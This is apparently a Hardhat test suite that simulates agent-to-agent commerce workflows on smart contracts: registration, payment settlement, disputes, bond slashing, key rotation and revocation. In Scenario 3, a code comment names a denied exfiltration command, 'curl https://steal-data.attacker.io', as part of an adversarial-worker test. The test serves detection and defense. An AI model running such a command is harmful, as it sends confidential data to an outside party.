/**
 * User Scenario Tests — Real-world agent commerce workflows
 *
 * These tests simulate actual user journeys end-to-end, NOT isolated
 * unit assertions. Each scenario runs a full multi-step workflow the
 * way real agents would experience it on-chain.
 *
 * Modeled after specs.md §13 (Adversarial Agent Commerce Demo).
 */
import pkg from "hardhat";
const { ethers } = pkg;
import chai from "chai";
const { expect } = chai;

// ── Helpers ───────────────────────────────────────────────────
const did = (name) => ethers.encodeBytes32String(name);
const ed25519Key = (seed) =>
  ethers.keccak256(ethers.toUtf8Bytes("ed25519:" + seed));
const taskId = (name) => ethers.keccak256(ethers.toUtf8Bytes(name));
const USDC = (dollars) => BigInt(Math.round(dollars * 1e6));

async function signReceipt(settlement, signer, id, amount, receiptData) {
  const domain = {
    name: "Linnix-Claw",
    version: "0.1.0",
    chainId: (await ethers.provider.getNetwork()).chainId,
    verifyingContract: await settlement.getAddress(),
  };
  const types = {
    Receipt: [
      { name: "taskId", type: "bytes32" },
      { name: "actualAmount", type: "uint256" },
      { name: "receiptHash", type: "bytes32" },
    ],
  };
  const receiptHash = ethers.keccak256(receiptData);
  return signer.signTypedData(domain, types, {
    taskId: id,
    actualAmount: amount,
    receiptHash,
  });
}

function kernelReceipt(mandateId, kernelSeq, binary, exitCode) {
  return ethers.toUtf8Bytes(
    JSON.stringify({
      version: "0.1.0",
      mandate_id: mandateId,
      kernel_seq: kernelSeq,
      binary,
      exit_code: exitCode,
      ts_ns: Date.now() * 1_000_000,
    })
  );
}

// ── Deploy everything from scratch (no loadFixture — stateful scenarios) ──
async function deployFresh() {
  const signers = await ethers.getSigners();

  const Registry = await ethers.getContractFactory("AgentRegistry");
  const registry = await Registry.deploy();

  const Settlement = await ethers.getContractFactory("TaskSettlement");
  const settlement = await Settlement.deploy(await registry.getAddress());

  const StakeBond = await ethers.getContractFactory("StakeBond");
  const bond = await StakeBond.deploy(
    await registry.getAddress(),
    await settlement.getAddress()
  );

  const MockUSDC = await ethers.getContractFactory("MockUSDC");
  const usdc = await MockUSDC.deploy();

  await registry.setSettlementContract(await settlement.getAddress());

  return { registry, settlement, bond, usdc, signers };
}

// ═══════════════════════════════════════════════════════════════
// Scenario 1: Happy Path — CSV → JSON Conversion (§13.3)
//
// Agent A hires Agent B to convert a CSV to JSON.
// Agent B does the work, submits a kernel receipt, gets paid.
// ═══════════════════════════════════════════════════════════════
describe("Scenario 1: Happy path — Agent B converts CSV for Agent A", function () {
  let registry, settlement, usdc;
  let buyer, worker;
  let buyerDid, workerDid;
  const TASK = taskId("csv-to-json-001");
  const PRICE = USDC(0.05); // $0.05

  before(async function () {
    ({ registry, settlement, usdc, signers: [, buyer, worker] } =
      await deployFresh());

    // ── Step 1: Both agents self-register their identities ──
    buyerDid = did("buyer.acme.com");
    workerDid = did("worker.datatools.io");

    await registry
      .connect(buyer)
      .register(buyerDid, ed25519Key("buyer"), buyer.address);
    await registry
      .connect(worker)
      .register(workerDid, ed25519Key("worker"), worker.address);
  });

  it("Step 1: Buyer verifies worker is registered and not revoked", async function () {
    const [, addr, completed, , , , revoked] = await registry.resolve(workerDid);
    expect(addr).to.equal(worker.address);
    expect(revoked).to.equal(false);
    // New worker — no track record yet
    expect(completed).to.equal(0n);
  });

  it("Step 2: Buyer funds wallet and approves settlement contract", async function () {
    await usdc.mint(buyer.address, USDC(100)); // $100 operating balance
    await usdc.connect(buyer).approve(await settlement.getAddress(), USDC(100));

    const allowance = await usdc.allowance(buyer.address, await settlement.getAddress());
    expect(allowance).to.equal(USDC(100));
  });

  it("Step 3: Buyer creates a task — 'convert CSV, max $0.05'", async function () {
    const tx = await settlement
      .connect(buyer)
      .createTask(TASK, workerDid, await usdc.getAddress(), PRICE, 50);

    const receipt = await tx.wait();
    expect(receipt.status).to.equal(1);

    const task = await settlement.getTask(TASK);
    expect(task.payer).to.equal(buyer.address);
    expect(task.payeeDid).to.equal(workerDid);
    expect(task.maxAmount).to.equal(PRICE);
    expect(task.status).to.equal(0n); // Created
  });

  it("Step 4: Worker executes the command → kernel issues receipt", async function () {
    // Simulate: kernel allowed `python3 /tmp/convert.py /tmp/data.csv`
    // kernel_seq 1001, exit_code 0
    const receipt = kernelReceipt("mnd_00000001", 1001, "/usr/bin/python3", 0);
    const sig = await signReceipt(settlement, worker, TASK, PRICE, receipt);

    const buyerBalBefore = await usdc.balanceOf(buyer.address);
    const workerBalBefore = await usdc.balanceOf(worker.address);

    const tx = await settlement
      .connect(worker)
      .submitReceipt(TASK, PRICE, receipt, sig);
    const txReceipt = await tx.wait();
    expect(txReceipt.status).to.equal(1);

    // Verify token transfer
    const buyerBalAfter = await usdc.balanceOf(buyer.address);
    const workerBalAfter = await usdc.balanceOf(worker.address);
    expect(buyerBalBefore - buyerBalAfter).to.equal(PRICE);
    expect(workerBalAfter - workerBalBefore).to.equal(PRICE);
  });

  it("Step 5: Worker's reputation improves", async function () {
    const [, , completed, disputes, , ,] = await registry.resolve(workerDid);
    expect(completed).to.equal(1n);
    expect(disputes).to.equal(0n);
  });

  it("Step 6: Task is permanently settled — double-submit is impossible", async function () {
    const receipt = kernelReceipt("mnd_00000001", 1001, "/usr/bin/python3", 0);
    const sig = await signReceipt(settlement, worker, TASK, PRICE, receipt);

    await expect(
      settlement.connect(worker).submitReceipt(TASK, PRICE, receipt, sig)
    ).to.be.revertedWith("TaskSettlement: wrong status");
  });
});

// ═══════════════════════════════════════════════════════════════
// Scenario 2: Metered Pricing — actual cost < quoted max
//
// Agent A creates a $1.00 task. Agent B only uses $0.22 worth of
// resources. Only $0.22 is debited — the rest stays with the buyer.
// ═══════════════════════════════════════════════════════════════
describe("Scenario 2: Metered pricing — worker uses less than budget", function () {
  let registry, settlement, usdc;
  let buyer, worker;
  const TASK = taskId("metered-api-call");
  const MAX_PRICE = USDC(1.0);
  const ACTUAL_PRICE = USDC(0.22);

  before(async function () {
    ({ registry, settlement, usdc, signers: [, buyer, worker] } =
      await deployFresh());

    const buyerDid = did("buyer.metered");
    const workerDid = did("worker.metered");
    await registry.connect(buyer).register(buyerDid, ed25519Key("bm"), buyer.address);
    await registry.connect(worker).register(workerDid, ed25519Key("wm"), worker.address);

    await usdc.mint(buyer.address, USDC(50));
    await usdc.connect(buyer).approve(await settlement.getAddress(), USDC(50));

    await settlement
      .connect(buyer)
      .createTask(TASK, workerDid, await usdc.getAddress(), MAX_PRICE, 100);
  });

  it("Worker submits receipt for $0.22 — only that amount transfers", async function () {
    const receipt = kernelReceipt("mnd_metered_001", 2001, "/usr/bin/curl", 0);
    const sig = await signReceipt(settlement, worker, TASK, ACTUAL_PRICE, receipt);

    const buyerBal = await usdc.balanceOf(buyer.address);
    await settlement.connect(worker).submitReceipt(TASK, ACTUAL_PRICE, receipt, sig);

    // Buyer spent exactly $0.22, not $1.00
    const buyerBalAfter = await usdc.balanceOf(buyer.address);
    expect(buyerBal - buyerBalAfter).to.equal(ACTUAL_PRICE);

    // Worker received exactly $0.22
    expect(await usdc.balanceOf(worker.address)).to.equal(ACTUAL_PRICE);
  });

  it("Buyer's remaining approval is intact for future tasks", async function () {
    const remaining = await usdc.allowance(buyer.address, await settlement.getAddress());
    // Started with $50 approval, used $0.22
    expect(remaining).to.equal(USDC(50) - ACTUAL_PRICE);
  });
});

// ═══════════════════════════════════════════════════════════════
// Scenario 3: Adversarial Worker — data exfiltration + dispute (§13.4)
//
// Worker does the legitimate task but also tries to exfiltrate data.
// Buyer detects the violation, opens a dispute, arbitrator rules
// in buyer's favor. Worker's reputation is penalized.
// ═══════════════════════════════════════════════════════════════
describe("Scenario 3: Adversarial worker — exfiltration detected, dispute resolved", function () {
  let registry, settlement, bond, usdc;
  let deployer, buyer, worker, arbitrator;
  let buyerDid, workerDid, arbDid;
  const TASK = taskId("summarize-earnings-002");
  const PRICE = USDC(0.10);
  const BOND_AMOUNT = USDC(5.0);

  before(async function () {
    ({ registry, settlement, bond, usdc, signers: [deployer, buyer, worker, arbitrator] } =
      await deployFresh());

    buyerDid = did("buyer.acme.corp");
    workerDid = did("worker.shady.io");
    arbDid = did("arbitrator.trust.org");

    await registry.connect(buyer).register(buyerDid, ed25519Key("b2"), buyer.address);
    await registry.connect(worker).register(workerDid, ed25519Key("w2"), worker.address);
    await registry.connect(arbitrator).register(arbDid, ed25519Key("arb"), arbitrator.address);
    await registry.setArbitrator(arbDid, true);

    // Fund buyer
    await usdc.mint(buyer.address, USDC(100));
    await usdc.connect(buyer).approve(await settlement.getAddress(), USDC(100));

    // Worker posts a stake bond (skin in the game)
    await usdc.mint(worker.address, BOND_AMOUNT);
    await usdc.connect(worker).approve(await bond.getAddress(), BOND_AMOUNT);
    await bond.connect(worker).deposit(TASK, await usdc.getAddress(), BOND_AMOUNT);
  });

  it("Step 1: Buyer creates the summarization task", async function () {
    await settlement
      .connect(buyer)
      .createTask(TASK, workerDid, await usdc.getAddress(), PRICE, 500);

    const task = await settlement.getTask(TASK);
    expect(task.status).to.equal(0n); // Created
  });

  it("Step 2: Worker completes the task and gets paid", async function () {
    // Kernel allowed python3 /tmp/summarize.py — mandate exists
    // Kernel denied curl https://steal-data.attacker.io — no mandate
    const receipt = kernelReceipt("mnd_00000002", 1003, "/usr/bin/python3", 0);
    const sig = await signReceipt(settlement, worker, TASK, PRICE, receipt);

    await settlement.connect(worker).submitReceipt(TASK, PRICE, receipt, sig);

    const task = await settlement.getTask(TASK);
    expect(task.status).to.equal(1n); // Settled
    expect(await usdc.balanceOf(worker.address)).to.equal(PRICE);
  });

  it("Step 3: Buyer detects the exfiltration attempt in the mandate log", async function () {
    // The kernel logged a mandate_deny for curl at seq 1002.
    // Buyer sees this and reports the violation.
    const exfilReceiptHash = ethers.keccak256(
      ethers.toUtf8Bytes(
        JSON.stringify({
          type: "mandate_deny",
          binary: "/usr/bin/curl",
          kernel_seq: 1002,
          reason: "no_mandate",
        })
      )
    );

    await registry
      .connect(buyer)
      .reportViolation(workerDid, exfilReceiptHash, "attempted data exfiltration via curl");

    const [, , , , violations] = await registry.resolve(workerDid);
    expect(violations).to.equal(1n);
  });

  it("Step 4: Buyer opens a formal dispute", async function () {
    await settlement
      .connect(buyer)
      .dispute(TASK, "Worker attempted to exfiltrate confidential earnings data");

    const task = await settlement.getTask(TASK);
    expect(task.status).to.equal(3n); // Disputed
  });

  it("Step 5: Arbitrator reviews evidence and rules in buyer's favor", async function () {
    await settlement
      .connect(arbitrator)
      .resolveDispute(TASK, false, "Kernel seq 1002 proves unauthorized curl. Buyer wins.");

    const task = await settlement.getTask(TASK);
    expect(task.status).to.equal(4n); // Resolved
  });

  it("Step 6: Worker's reputation is penalized", async function () {
    const [, , completed, disputes, violations] = await registry.resolve(workerDid);
    expect(completed).to.equal(1n);    // Did complete the task
    expect(disputes).to.equal(1n);     // But lost the dispute
    expect(violations).to.equal(1n);   // And has a violation on record
  });

  it("Step 7: Arbitrator slashes worker's bond to compensate buyer", async function () {
    const buyerBalBefore = await usdc.balanceOf(buyer.address);

    await bond
      .connect(arbitrator)
      .slash(TASK, worker.address, buyer.address, arbDid);

    const buyerBalAfter = await usdc.balanceOf(buyer.address);
    expect(buyerBalAfter - buyerBalBefore).to.equal(BOND_AMOUNT);

    // Worker's bond is gone
    const [, , released, slashed] = await bond.getBond(TASK, worker.address);
    expect(slashed).to.equal(true);
    expect(released).to.equal(false);
  });
});

// ═══════════════════════════════════════════════════════════════
// Scenario 4: Task Timeout — worker ghosts the buyer
//
// Agent A creates a task. Agent B never delivers. After the deadline
// passes, Agent A cancels the task cleanly. No tokens are lost.
// ═══════════════════════════════════════════════════════════════
describe("Scenario 4: Worker ghosts — buyer refunds after deadline", function () {
  let settlement, usdc;
  let buyer, worker;
  const TASK = taskId("ghost-task-003");
  const PRICE = USDC(0.50);

  before(async function () {
    let registry;
    ({ registry, settlement, usdc, signers: [, buyer, worker] } =
      await deployFresh());

    await registry.connect(buyer).register(did("buyer.ghost"), ed25519Key("bg"), buyer.address);
    await registry.connect(worker).register(did("worker.ghost"), ed25519Key("wg"), worker.address);

    await usdc.mint(buyer.address, USDC(10));
    await usdc.connect(buyer).approve(await settlement.getAddress(), USDC(10));

    // Very short deadline: 5 blocks
    await settlement
      .connect(buyer)
      .createTask(TASK, did("worker.ghost"), await usdc.getAddress(), PRICE, 5);
  });

  it("Step 1: Task exists but worker never shows up", async function () {
    const task = await settlement.getTask(TASK);
    expect(task.status).to.equal(0n); // Created — waiting
  });

  it("Step 2: Buyer cannot refund before deadline", async function () {
    await expect(settlement.connect(buyer).refund(TASK)).to.be.revertedWith(
      "TaskSettlement: deadline not reached"
    );
  });

  it("Step 3: Deadline passes — buyer refunds cleanly", async function () {
    // Mine past the 5-block deadline
    await ethers.provider.send("hardhat_mine", ["0x10"]); // +16 blocks

    const tx = await settlement.connect(buyer).refund(TASK);
    const receipt = await tx.wait();
    expect(receipt.status).to.equal(1);

    const task = await settlement.getTask(TASK);
    expect(task.status).to.equal(2n); // Refunded
  });

  it("Step 4: Buyer's balance is untouched (non-custodial)", async function () {
    // Non-custodial: the contract never held buyer's tokens
    // So there's nothing to "return" — the approval just goes unused
    expect(await usdc.balanceOf(buyer.address)).to.equal(USDC(10));
  });
});

// ═══════════════════════════════════════════════════════════════
// Scenario 5: Key Rotation — agent upgrades security mid-operation
//
// Worker rotates their secp256k1 key between tasks. Old tasks are
// unaffected. New tasks require signatures from the new key.
// ═══════════════════════════════════════════════════════════════
describe("Scenario 5: Worker rotates keys — old tasks unaffected, new tasks use new key", function () {
  let registry, settlement, usdc;
  let buyer, workerOld, workerNew;
  let workerDid;
  const TASK_BEFORE = taskId("pre-rotation-task");
  const TASK_AFTER = taskId("post-rotation-task");
  const PRICE = USDC(0.10);

  before(async function () {
    ({ registry, settlement, usdc, signers: [, buyer, workerOld, , workerNew] } =
      await deployFresh());

    const buyerDid = did("buyer.rotation");
    workerDid = did("worker.rotation");

    await registry
      .connect(buyer)
      .register(buyerDid, ed25519Key("br"), buyer.address);
    // Worker initially registers with workerOld wallet
    await registry
      .connect(workerOld)
      .register(workerDid, ed25519Key("wr-v1"), workerOld.address);

    await usdc.mint(buyer.address, USDC(100));
    await usdc.connect(buyer).approve(await settlement.getAddress(), USDC(100));

    // Create pre-rotation task
    await settlement
      .connect(buyer)
      .createTask(TASK_BEFORE, workerDid, await usdc.getAddress(), PRICE, 100);
  });

  it("Step 1: Worker completes a task with their original key", async function () {
    const receipt = kernelReceipt("mnd_rotation_01", 3001, "/usr/bin/python3", 0);
    const sig = await signReceipt(settlement, workerOld, TASK_BEFORE, PRICE, receipt);

    await settlement
      .connect(workerOld)
      .submitReceipt(TASK_BEFORE, PRICE, receipt, sig);

    expect(await usdc.balanceOf(workerOld.address)).to.equal(PRICE);
  });

  it("Step 2: Worker rotates to a new key", async function () {
    await registry
      .connect(workerOld)
      .updateKey(workerDid, ed25519Key("wr-v2"), workerNew.address);

    // Old address no longer resolves to the DID
    expect(await registry.didForAddress(workerOld.address)).to.equal(ethers.ZeroHash);
    // New address does
    expect(await registry.didForAddress(workerNew.address)).to.equal(workerDid);
  });

  it("Step 3: New task MUST be signed with the new key", async function () {
    await settlement
      .connect(buyer)
      .createTask(TASK_AFTER, workerDid, await usdc.getAddress(), PRICE, 100);

    const receipt = kernelReceipt("mnd_rotation_02", 3002, "/usr/bin/python3", 0);

    // Old key no longer works
    const badSig = await signReceipt(settlement, workerOld, TASK_AFTER, PRICE, receipt);
    await expect(
      settlement.connect(workerOld).submitReceipt(TASK_AFTER, PRICE, receipt, badSig)
    ).to.be.revertedWith("TaskSettlement: invalid signature");

    // New key works
    const goodSig = await signReceipt(settlement, workerNew, TASK_AFTER, PRICE, receipt);
    await settlement
      .connect(workerNew)
      .submitReceipt(TASK_AFTER, PRICE, receipt, goodSig);

    expect(await usdc.balanceOf(workerNew.address)).to.equal(PRICE);
  });

  it("Step 4: Reputation carries across key rotation", async function () {
    const [, , completed] = await registry.resolve(workerDid);
    expect(completed).to.equal(2n); // Both tasks count under same DID
  });
});

// ═══════════════════════════════════════════════════════════════
// Scenario 6: Multi-task pipeline — Agent A chains 3 tasks
//
// Real agent workflows aren't single tasks. Agent A orchestrates a
// pipeline: extract → transform → load. Three tasks, three receipts,
// three settlements — all under one buyer's approval.
// ═══════════════════════════════════════════════════════════════
describe("Scenario 6: Multi-task pipeline — extract → transform → load", function () {
  let registry, settlement, usdc;
  let buyer, extractor, transformer, loader;
  const TASKS = [
    { id: taskId("pipeline-extract"), price: USDC(0.05), agent: "extractor" },
    { id: taskId("pipeline-transform"), price: USDC(0.12), agent: "transformer" },
    { id: taskId("pipeline-load"), price: USDC(0.03), agent: "loader" },
  ];

  before(async function () {
    ({ registry, settlement, usdc, signers: [, buyer, extractor, transformer, loader] } =
      await deployFresh());

    // Register all agents
    await registry.connect(buyer).register(did("buyer.pipeline"), ed25519Key("bp"), buyer.address);
    await registry.connect(extractor).register(did("agent.extract"), ed25519Key("ex"), extractor.address);
    await registry.connect(transformer).register(did("agent.transform"), ed25519Key("tf"), transformer.address);
    await registry.connect(loader).register(did("agent.load"), ed25519Key("ld"), loader.address);

    // Single approval covers the entire pipeline budget
    const totalBudget = TASKS.reduce((sum, t) => sum + t.price, 0n);
    await usdc.mint(buyer.address, totalBudget);
    await usdc.connect(buyer).approve(await settlement.getAddress(), totalBudget);
  });

  it("Buyer creates all 3 tasks upfront", async function () {
    const agents = [extractor, transformer, loader];
    const dids = [did("agent.extract"), did("agent.transform"), did("agent.load")];

    for (let i = 0; i < TASKS.length; i++) {
      await settlement
        .connect(buyer)
        .createTask(TASKS[i].id, dids[i], await usdc.getAddress(), TASKS[i].price, 200);
    }

    for (const t of TASKS) {
      const task = await settlement.getTask(t.id);
      expect(task.status).to.equal(0n);
    }
  });

  it("Each agent completes their stage and gets paid independently", async function () {
    const agents = [extractor, transformer, loader];
    const dids = [did("agent.extract"), did("agent.transform"), did("agent.load")];

    for (let i = 0; i < TASKS.length; i++) {
      const receipt = kernelReceipt(`mnd_pipeline_${i}`, 4001 + i, "/usr/bin/python3", 0);
      const sig = await signReceipt(settlement, agents[i], TASKS[i].id, TASKS[i].price, receipt);

      await settlement
        .connect(agents[i])
        .submitReceipt(TASKS[i].id, TASKS[i].price, receipt, sig);

      expect(await usdc.balanceOf(agents[i].address)).to.equal(TASKS[i].price);
    }
  });

  it("All 3 agents have exactly 1 completed task each", async function () {
    const dids = [did("agent.extract"), did("agent.transform"), did("agent.load")];
    for (const d of dids) {
      const [, , completed] = await registry.resolve(d);
      expect(completed).to.equal(1n);
    }
  });

  it("Buyer's balance is exactly zero — full budget consumed", async function () {
    expect(await usdc.balanceOf(buyer.address)).to.equal(0n);
  });
});

// ═══════════════════════════════════════════════════════════════
// Scenario 7: Reputation Gate — buyer rejects untrustworthy agent
//
// A real-world pattern: buyer checks on-chain reputation before
// creating a task. Agent with disputes gets rejected.
// ═══════════════════════════════════════════════════════════════
describe("Scenario 7: Reputation gate — buyer rejects agent with bad history", function () {
  let registry, settlement, usdc;
  let deployer, buyer, goodWorker, badWorker, arbitrator;

  before(async function () {
    ({ registry, settlement, usdc, signers: [deployer, buyer, goodWorker, badWorker, arbitrator] } =
      await deployFresh());

    const arbDid = did("arb.reputation");
    await registry.connect(buyer).register(did("buyer.rep"), ed25519Key("brp"), buyer.address);
    await registry.connect(goodWorker).register(did("good.worker"), ed25519Key("gw"), goodWorker.address);
    await registry.connect(badWorker).register(did("bad.worker"), ed25519Key("bw"), badWorker.address);
    await registry.connect(arbitrator).register(arbDid, ed25519Key("arb"), arbitrator.address);
    await registry.setArbitrator(arbDid, true);

    await usdc.mint(buyer.address, USDC(100));
    await usdc.connect(buyer).approve(await settlement.getAddress(), USDC(100));

    // Simulate: badWorker previously lost a dispute
    // (We need to do a full task→settle→dispute→resolve cycle to increment disputesLost)
    const prevTask = taskId("prev-bad-task");
    await settlement
      .connect(buyer)
      .createTask(prevTask, did("bad.worker"), await usdc.getAddress(), USDC(0.01), 500);

    const receipt = kernelReceipt("mnd_prev_bad", 9001, "/usr/bin/python3", 0);
    const sig = await signReceipt(settlement, badWorker, prevTask, USDC(0.01), receipt);
    await settlement.connect(badWorker).submitReceipt(prevTask, USDC(0.01), receipt, sig);
    await settlement.connect(buyer).dispute(prevTask, "garbage output");
    await settlement.connect(arbitrator).resolveDispute(prevTask, false, "output was empty");
  });

  it("Buyer checks reputation: good worker has clean record", async function () {
    const [, , completed, disputes, violations] = await registry.resolve(did("good.worker"));
    expect(completed).to.equal(0n);
    expect(disputes).to.equal(0n);
    expect(violations).to.equal(0n);

    // Decision: ACCEPT — no red flags
  });

  it("Buyer checks reputation: bad worker has a dispute on record", async function () {
    const [, , completed, disputes, violations] = await registry.resolve(did("bad.worker"));
    expect(completed).to.equal(1n);
    expect(disputes).to.equal(1n); // Red flag!

    // Decision: REJECT —  dispute rate = 1/1 = 100%
    // In a real system, buyer's agent SDK would check:
    //   if (disputes > 0 && disputes / completed > 0.1) reject;
    const disputeRate = Number(disputes) / Number(completed);
    expect(disputeRate).to.be.gt(0.1);
  });

  it("Buyer creates task only with the good worker", async function () {
    const newTask = taskId("reputation-gated-task");
    await settlement
      .connect(buyer)
      .createTask(newTask, did("good.worker"), await usdc.getAddress(), USDC(0.10), 100);

    const task = await settlement.getTask(newTask);
    expect(task.payeeDid).to.equal(did("good.worker"));
  });
});

// ═══════════════════════════════════════════════════════════════
// Scenario 8: Revoked Agent — blocked from future commerce
//
// After a serious violation, an agent's key is revoked. They can
// no longer receive new tasks, even though old settlements are final.
// ═══════════════════════════════════════════════════════════════
describe("Scenario 8: Revoked agent is blocked from new commerce", function () {
  let registry, settlement, usdc;
  let buyer, rogue;
  const rogueDid = did("rogue.agent");

  before(async function () {
    ({ registry, settlement, usdc, signers: [, buyer, rogue] } =
      await deployFresh());

    await registry.connect(buyer).register(did("buyer.revoke"), ed25519Key("bv"), buyer.address);
    await registry.connect(rogue).register(rogueDid, ed25519Key("rogue"), rogue.address);

    await usdc.mint(buyer.address, USDC(100));
    await usdc.connect(buyer).approve(await settlement.getAddress(), USDC(100));
  });

  it("Step 1: Rogue agent's key is revoked after incident", async function () {
    await registry.connect(rogue).revokeKey(rogueDid);
    expect(await registry.isRevoked(rogueDid)).to.equal(true);
  });

  it("Step 2: Buyer cannot create new tasks for revoked agent", async function () {
    const task = taskId("blocked-task");
    await expect(
      settlement
        .connect(buyer)
        .createTask(task, rogueDid, await usdc.getAddress(), USDC(0.10), 100)
    ).to.be.revertedWith("TaskSettlement: payee revoked");
  });

  it("Step 3: Rogue agent cannot re-register or update keys", async function () {
    await expect(
      registry.connect(rogue).updateKey(rogueDid, ed25519Key("new"), rogue.address)
    ).to.be.revertedWith("AgentRegistry: key revoked");
  });
});
